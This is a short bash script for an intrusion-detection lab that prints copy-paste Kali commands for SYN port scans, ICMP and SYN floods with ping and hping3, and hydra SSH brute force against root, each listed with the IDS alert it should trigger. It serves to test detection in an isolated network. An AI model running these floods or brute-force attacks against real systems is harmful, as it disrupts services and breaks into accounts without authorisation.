#!/usr/bin/env bash

# demo_attack.sh
# --------------
# This script does NOT launch attacks itself. Instead it prints
# ready‑to‑use commands that you can copy/paste on the Kali VM
# in your isolated lab.

cat <<'EOF'
=== IDS Demo – Kali Attack Scenarios ===

Run these commands on your Kali attacker VM. Replace IP addresses
with the victim server IP and the internal IDS IP in your lab.

1) TCP SYN port scan (nmap)
---------------------------
  # Basic SYN scan against victim
  nmap -sS -p 1-1000 VICTIM_IP

  # More aggressive scan (faster, more suspicious)
  nmap -sS -T4 -p 1-10000 VICTIM_IP

Expected IDS alerts:
  - TCP_SYN_SCAN
  - PORT_SWEEP
  - MULTITARGET_SCAN (if scanning many hosts)

2) ICMP flood (ping flood)
--------------------------
  # High‑rate ping towards victim
  ping -f -s 100 VICTIM_IP

  # Or using hping3 (if installed)
  hping3 -1 --flood -V VICTIM_IP

Expected IDS alerts:
  - ICMP_FLOOD

3) SSH brute‑force simulation
-----------------------------
  # Using hydra (installed on Kali) against victim SSH
  hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://VICTIM_IP

  # Or generate many manual SSH attempts in a loop
  for i in $(seq 1 50); do
      ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 user@VICTIM_IP exit
  done

Expected IDS alerts:
  - SSH_BRUTEFORCE

4) SYN flood behaviour
----------------------
  # Using hping3 to generate SYN flood against victim
  hping3 -S --flood -p 80 VICTIM_IP

Expected IDS alerts:
  - TCP_SYN_FLOOD

Remember: keep this inside an isolated VirtualBox internal network
for safe academic experimentation only.
EOF

